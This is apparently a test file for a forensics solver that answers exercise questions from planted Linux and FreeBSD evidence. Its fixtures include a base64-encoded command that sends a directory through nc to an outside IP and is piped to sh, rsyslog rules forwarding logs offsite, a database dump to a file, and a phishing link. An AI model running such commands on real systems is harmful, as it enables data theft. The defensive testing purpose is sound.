#!/usr/bin/env python3
"""Offline tests of forensics-answer.py's question solvers (Linux and FreeBSD). Each case builds its evidence in a
temp directory and points the solver at it, so nothing on the host is read.

Run: python3 -I -B tests/test-forensics-solvers.py   (prints "ok", or one FAIL line per broken case)
"""
import base64, builtins, calendar, codecs, gzip, importlib.util, os, re, sqlite3, sys, tempfile, time

root = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..")
sys.dont_write_bytecode = True
sys.argv = ["forensics-answer.py"]
spec = importlib.util.spec_from_file_location("fa", os.path.join(root, "forensics-answer.py"))
fa = importlib.util.module_from_spec(spec)
spec.loader.exec_module(fa)
fails = 0
real_glob, real_isfile, real_open = fa.glob.glob, fa.os.path.isfile, builtins.open


def eq(name, want, got):
    global fails
    if want != got:
        fails += 1
        print(f"FAIL {name}\n  expected: {want!r}\n  actual:   {got!r}")


def solve(q):
    """The answer main() would write: the first matching kind that returns something."""
    for rx, fn in fa.KINDS:
        if re.search(rx, q, re.I):
            ans, _ = fn(q)
            if ans:
                return fn.__name__, ans
    return None, []


def epoch(s):
    return calendar.timegm(time.strptime(s, "%Y-%m-%dT%H:%M:%SZ"))


def redirect(prefix, target):
    """Make the module see `target` wherever it looks under `prefix` (glob, isfile, open)."""
    fix = lambda p: target + p[len(prefix):] if isinstance(p, str) and p.startswith(prefix) else p
    fa.glob.glob = lambda p, **k: [prefix + r[len(target):] if r.startswith(target) else r for r in real_glob(fix(p), **k)]
    fa.os.path.isfile = lambda p: real_isfile(fix(p))
    builtins.open = lambda p, *a, **k: real_open(fix(p), *a, **k)


def restore():
    fa.glob.glob, fa.os.path.isfile, builtins.open = real_glob, real_isfile, real_open


d = tempfile.mkdtemp()

# --- Unix timestamps: the date or the time of the line that matches the question, not every date in the log
os.makedirs(d + "/log")
open(d + "/log/instrument.log", "w").write(
    f"{epoch('2026-02-28T22:00:04Z')} bench self-test ok\n"
    f"{epoch('2026-03-01T02:17:45Z')} remote console login accepted from 203.0.113.9\n"
    f"{epoch('2026-03-01T06:00:03Z')} bench self-test ok\n")
eq("unix date", ("s_unix_date", ["2026-03-01"]), solve(
    f"The instrument log in {d}/log stores times as Unix timestamps. On which date (UTC) was the remote console "
    "login recorded? ( EXAMPLE: 2026-01-31 )"))
eq("unix time of day", ("s_unix_date", ["02:17"]), solve(
    f"The controller's log in {d}/log stores times as Unix timestamps. At what time (UTC) did it record the remote "
    "console login? ( EXAMPLE: 14:05 )"))

# --- the IP in a log the question names by path
open(d + "/log/wrap.log", "w").write("2026-02-09 04:18:01 wrap: connection from 198.51.100.77 spawned x\n")
eq("ip in a named log", ("s_path_ip", ["198.51.100.77"]), solve(
    f"A tcp_wrappers rule runs an unknown program. That program's log in {d}/log/wrap.log records which IP address?"))

# --- syslog forwarding target (rsyslog @@host:port and omfwd target="...")
os.makedirs(d + "/rsyslog.d")
open(d + "/rsyslog.d/40-x.conf", "w").write("# forward everything\n*.* @@198.51.100.23:514\n")
fa.glob.glob = lambda p, **k: real_glob(d + "/rsyslog.d/*") if p == "/etc/rsyslog.d/*" else []
eq("rsyslog @@", ("s_rsyslog_forward", ["198.51.100.23"]), solve(
    "A rsyslog drop-in forwards every log message to an outside address. Which IP address?"))
open(d + "/rsyslog.d/40-x.conf", "w").write('*.* action(type="omfwd" target="203.0.113.77" port="514")\n')
eq("rsyslog omfwd", ("s_rsyslog_forward", ["203.0.113.77"]), solve(
    "A rsyslog drop-in forwards every log message to an outside address. Which IP address?"))
restore()

# --- libmap target directory (FreeBSD)
os.makedirs(d + "/libmap.d")
open(d + "/libmap.d/m.conf", "w").write("libcalendar.so.5 /usr/local/lib/tidal/libcalendar.so.5\n")
fa.glob.glob = lambda p, **k: real_glob(d + "/libmap.d/*") if p == "/usr/local/etc/libmap.d/*" else []
eq("libmap dir", ("s_libmap_dir", ["tidal"]), solve(
    "A libmap.d file redirects a system library to an unknown path. Which directory does it name under /usr/local/lib?"))
restore()

# --- browser history in a Firefox ESR profile, read without the sqlite3 program
home = d + "/home/bron"
prof = home + "/.mozilla/firefox-esr/abcd1234.old-esr"
os.makedirs(prof)
c = sqlite3.connect(prof + "/places.sqlite")
c.execute("create table moz_places(url text)")
c.executemany("insert into moz_places values(?)", [("https://portal.lab.example/samples",),
                                                   ("https://drop.badhost.net/upload",)])
c.commit(); c.close()
real_homes = fa.home_dirs
fa.home_dirs = lambda: [home]
real_sh = fa.sh
fa.sh = lambda cmd, timeout=60: ""  # no sqlite3 program on the host
eq("firefox-esr upload host", ("s_browser_upload", ["drop.badhost.net"]), solve(
    "bron's old Firefox ESR profile still has its browsing history. To which host was a grade sheet uploaded?"))
fa.sh = real_sh

# --- bank number in a base64 mail attachment
mail = home + "/.thunderbird/x.default-release/Mail/Local Folders"
os.makedirs(mail)
att = base64.b64encode(b"Refund account: 40-11-22 31926819 (Bank)").decode()
open(mail + "/Sent", "w").write(f"""From - Wed Mar 08 19:31:02 2026
From: Council <clerk@council.example>
Subject: refund
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="P"

--P
Content-Type: text/plain

See the attached note.

--P
Content-Type: text/plain; name="a.txt"
Content-Disposition: attachment; filename="a.txt"
Content-Transfer-Encoding: base64

{att}
--P--
""")
eq("bank in attachment", ("s_bank", ["40-11-22 31926819"]), solve(
    "An email in bron's Thunderbird 'Sent' folder carried a small text attachment. Which bank account (sort code "
    "and number) does the attachment give? ( EXAMPLE: 11-22-33 12345678 )"))
fa.home_dirs = real_homes

# --- apt history: the account name (not the uid), no epochs, no automatic dependencies
os.makedirs(d + "/apt")
with gzip.open(d + "/apt/history.log.1.gz", "wt") as g:
    g.write("""Start-Date: 2026-03-07  10:02:11
Commandline: apt-get -y install libreoffice-calc
Requested-By: owain (1001)
Install: libreoffice-calc:amd64 (1:7.3.7-0ubuntu0.22.04.1)
End-Date: 2026-03-07  10:03:40

Start-Date: 2026-03-08  19:05:33
Commandline: apt install stunnel4
Requested-By: corvin (1009)
Install: stunnel4:amd64 (3:5.63-1build1), libbar1:amd64 (1:5.3.5-1, automatic)
End-Date: 2026-03-08  19:05:39
""")
fa.glob.glob = lambda p, **k: real_glob(d + "/apt/history.log*") if p.startswith("/var/log/apt/history") else real_glob(p, **k)
real_auth = fa.authorized_users
fa.authorized_users = lambda: {"owain", "student"}
eq("apt history", ("s_apt_hist", ["stunnel4"]), solve(
    "APT's older, compressed history log shows a package installed by an account that is not on the staff list. "
    "Which package?"))
fa.authorized_users = real_auth
restore()

# --- e-mail address in a note in a named folder ("<user>'s Documents folder")
os.makedirs(d + "/home/tam/Documents")
open(d + "/home/tam/Documents/rollup-sent.txt", "w").write("Noon rollup copied to drop.box@stormwatch.net\n")
real_folders = fa.folders_in
fa.folders_in = lambda q: [d + "/home/tam/Documents"]
eq("e-mail in a folder note", ("s_folder_email", ["drop.box@stormwatch.net"]), solve(
    "A note in tam's Documents folder names a mailbox the rollup was sent to. Which address? "
    "( EXAMPLE: name@example.com )"))
fa.folders_in = real_folders

# --- letter-rotation note in "<user>'s .plan file"
os.makedirs(d + "/home/tamsyn")
open(d + "/home/tamsyn/.plan", "w").write(codecs.encode(
    "Note to self: the console code word is spindrift. Change it after the equinox.\n", "rot13"))
redirect("/home/", d + "/home/")
eq("rot13 dotfile", ("s_rotation", ["spindrift"]), solve(
    "tamsyn's .plan file holds a note scrambled with a simple letter-rotation cipher. What is the code word in it?"))
restore()

# --- a sentence of evidence: the asked-for word, not the sentence
eq("pick 'to' number", "71", fa.pick_from_sentence(
    "To what relative humidity (percent) was cave 2 set? ( EXAMPLE: 90 )", "cave 2 humidity setpoint changed from 94 to 71 percent by remote console"))
eq("pick word after 'to' when asked 'with what'", "cider", fa.pick_from_sentence(
    "With what was the rind washed instead of brine?", "rind wash for batch 117 switched to cider on remote instruction"))
eq("full text wanted", True, fa.wants_full_text("What does the hidden note say?"))

# --- xattr note that is a sentence
real_x, real_f = fa.xattr_values, fa.folders_in
os.makedirs(d + "/batches")
open(d + "/batches/b.csv", "w").write("x\n")
fa.folders_in = lambda q: [d + "/batches"]
fa.xattr_values = lambda p: {"grader": "rind wash for batch 117 switched to cider on remote instruction"} if p.endswith("b.csv") else {}
eq("xattr sentence -> word", ("s_xattr", ["cider"]), solve(
    "The spoiled batch sheet in /var/cave/batches carries a note hidden in an extended attribute (user namespace). With what was the rind washed instead of brine?"))
eq("xattr full note", ("s_xattr", ["rind wash for batch 117 switched to cider on remote instruction"]), solve(
    "A file in /var/cave/batches has a note in an extended attribute. What does the note say?"))
fa.xattr_values, fa.folders_in = real_x, real_f

# --- syslog message by tag
os.makedirs(d + "/varlog")
open(d + "/varlog/messages", "w").write(
    "Oct  2 03:10:01 dairy cron[1]: (root) CMD (x)\n"
    "Oct  2 03:11:44 dairy cave-climate[812]: cave 2 humidity setpoint changed from 94 to 71 percent by remote console\n")
redirect("/var/log/", d + "/varlog/")
eq("syslog tag", ("s_syslog_tag", ["71"]), solve(
    "The system log has a message from the cave controller (tag cave-climate) about the humidity change. To what relative humidity (percent) was cave 2 set? ( EXAMPLE: 90 )"))
restore()

# --- base64 command in a user's history
real_h = fa.history_lines
cmd = base64.b64encode(b"tar czf - /var/cave/batches | nc 198.51.100.23 9001").decode()
fa.history_lines = lambda: [("/home/perpetua/.sh_history", "ls /var/cave/batches"),
                            ("/home/perpetua/.sh_history", f"echo '{cmd}' | b64decode -r | sh"),
                            ("/home/other/.sh_history", "echo " + base64.b64encode(b"ping 203.0.113.1").decode())]
eq("history base64 ip", ("s_history_b64_ip", ["198.51.100.23"]), solve(
    "perpetua's sh history shows a base64-encoded command being decoded and run. To which IP address did that command send the batch sheets?"))
fa.history_lines = real_h

# --- pf anchor that opens a port
os.makedirs(d + "/etc/pf.anchors")
open(d + "/etc/pf.conf", "w").write('set skip on lo0\nanchor "blacklistd/*"\nanchor "cave-maint"\nload anchor "cave-maint" from "/etc/pf.anchors/cave-maint"\nanchor quiet\npass in proto tcp to port 22\n')
open(d + "/etc/pf.anchors/cave-maint", "w").write("pass in quick proto tcp to port 6464\n")
open(d + "/etc/pf.anchors/quiet", "w").write("block in quick from 192.0.2.0/24\n")
redirect("/etc/", d + "/etc/")
eq("pf anchor", ("s_pf_anchor", ["cave-maint"]), solve(
    "pf loads extra rules from an anchor that opens a port nobody needs. What is the anchor's name?"))
restore()

# --- answer shaped like the EXAMPLE, picked out of a note
eq("shape from example", "QX5512093UK", fa.pick_from_sentence(
    "Which parcel number does the note give? ( EXAMPLE: AB0000000CD )", "parcel diverted, use QX5512093UK from now"))
eq("plain example gives no shape", None, fa.example_shape("Which colour? ( EXAMPLE: blue )"))
eq("short number gives no shape", None, fa.example_shape("How many? ( EXAMPLE: 3 )"))
real_x, real_f = fa.xattr_values, fa.folders_in
fa.folders_in = lambda q: [d + "/batches"]
fa.xattr_values = lambda p: {"courier": "redirected parcel, new tracking QX5512093UK"} if p.endswith("b.csv") else {}
eq("xattr shaped answer", ("s_xattr", ["QX5512093UK"]), solve(
    "One file in /srv/x carries a note hidden in an extended attribute. Which courier tracking number does the note give? ( EXAMPLE: AB0000000CD )"))
fa.xattr_values, fa.folders_in = real_x, real_f

# --- database client history: the export file
real_homes = fa.home_dirs
os.makedirs(d + "/home/nell")
open(d + "/home/nell/.mysql_history", "w").write(
    "_HiStOrY_V2_\nuse\\040shop;\nselect\\040*\\040from\\040buyers\\040into\\040outfile\\040'/tmp/buyers-dump.csv';\nexit\n")
fa.home_dirs = lambda: [d + "/home/nell", d + "/home/other"]
eq("mysql history export", ("s_db_history", ["buyers-dump.csv"]), solve(
    "nell's MariaDB client keeps a history of the statements typed into it. Into which file name was the buyers table exported? ( EXAMPLE: export.csv )"))
open(d + "/home/nell/.psql_history", "w").write("\\copy orders to '/var/tmp/orders.out' csv\n")
os.remove(d + "/home/nell/.mysql_history")
eq("psql \\copy export", ("s_db_history", ["orders.out"]), solve(
    "nell's PostgreSQL client history shows a table being exported. Into which file name? ( EXAMPLE: export.csv )"))
fa.home_dirs = real_homes

# --- failed web logins before success, compressed access log
os.makedirs(d + "/wlog/apache2")
rows = ['198.51.100.4 - - [1/Apr/2026:10:00:00 +0000] "GET /admin/ HTTP/1.1" 401 10 "-" "x"'] * 3 + \
       ['192.0.2.50 - - [1/Apr/2026:10:00:01 +0000] "GET /admin/ HTTP/1.1" 401 10 "-" "x"'] * 5 + \
       ['192.0.2.50 - - [1/Apr/2026:10:00:09 +0000] "GET /admin/ HTTP/1.1" 200 99 "-" "x"',
        '192.0.2.50 - - [1/Apr/2026:10:00:10 +0000] "GET /admin/ HTTP/1.1" 401 10 "-" "x"']
with gzip.open(d + "/wlog/apache2/access.log.2.gz", "wt") as fh:
    fh.write("\n".join(rows) + "\n")
open(d + "/wlog/apache2/access.log", "w").write(rows[0] + "\n")
redirect("/var/log/", d + "/wlog/")
real_j, real_sh = fa.journal, fa.sh
fa.journal = lambda a="": ""
fa.sh = lambda cmd, timeout=60: gzip.open(cmd[-1].replace("/var/log/", d + "/wlog/"), "rt").read() if cmd[0] == "zcat" else real_sh(cmd, timeout)
eq("401s before getting in", ("s_fail_count", ["5"]), solve(
    "An older, compressed Apache access log shows one address guessing the password of the admin page. How many failed attempts (status 401) did it make before it got in? ( EXAMPLE: 3 )"))
restore(); fa.journal, fa.sh = real_j, real_sh

# --- link domain in a base64 HTML mail
os.makedirs(d + "/vmail")
html = base64.b64encode(b'<p>Please confirm your card at <a href="https://pay-verify.example.net/x">this page</a>.</p>').decode()
open(d + "/vmail/rhoda", "w").write(
    "From shop@coop.example Tue Apr 14 20:51:09 2026\nFrom: Shop <shop@coop.example>\nSubject: card details\n"
    "MIME-Version: 1.0\nContent-Type: text/html; charset=UTF-8\nContent-Transfer-Encoding: base64\n\n" + html + "\n\n"
    "From news@coop.example Tue Apr 14 21:00:00 2026\nFrom: News <news@coop.example>\nSubject: newsletter\n\n"
    "See https://events.example.org/ for the fair.\n")
fa.home_dirs = lambda: [d + "/home/rhoda"]
real_mb = fa.mailboxes; fa.mailboxes = lambda users: [d + "/vmail/rhoda"]
eq("mail link domain", ("s_mail_link", ["pay-verify.example.net"]), solve(
    "rhoda's local mailbox holds an email that asked members to re-enter their card details. Which domain did its link point to? ( EXAMPLE: example.com )"))
fa.mailboxes, fa.home_dirs = real_mb, real_homes

# --- a CA file a named user downloaded, not the stock bundle
import subprocess
os.makedirs(d + "/home/osric/Downloads")
subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "1", "-subj", "/CN=Plugin Root CA/O=Gatekeeper Trust Ltd",
                "-keyout", d + "/k.pem", "-out", d + "/home/osric/Downloads/plugin-ca.pem"], capture_output=True, check=True)
fa.home_dirs = lambda: ["/root", d + "/home/osric"]
eq("cert in the user's downloads", ("s_cert", ["Gatekeeper Trust Ltd"]), solve(
    "osric downloaded a certificate authority file that a 'security plug-in' asked him to trust. Which organization (O=) does its subject name? ( EXAMPLE: Example Ltd )"))
fa.home_dirs = real_homes

print("ok" if not fails else f"{fails} failure(s)")
sys.exit(1 if fails else 0)
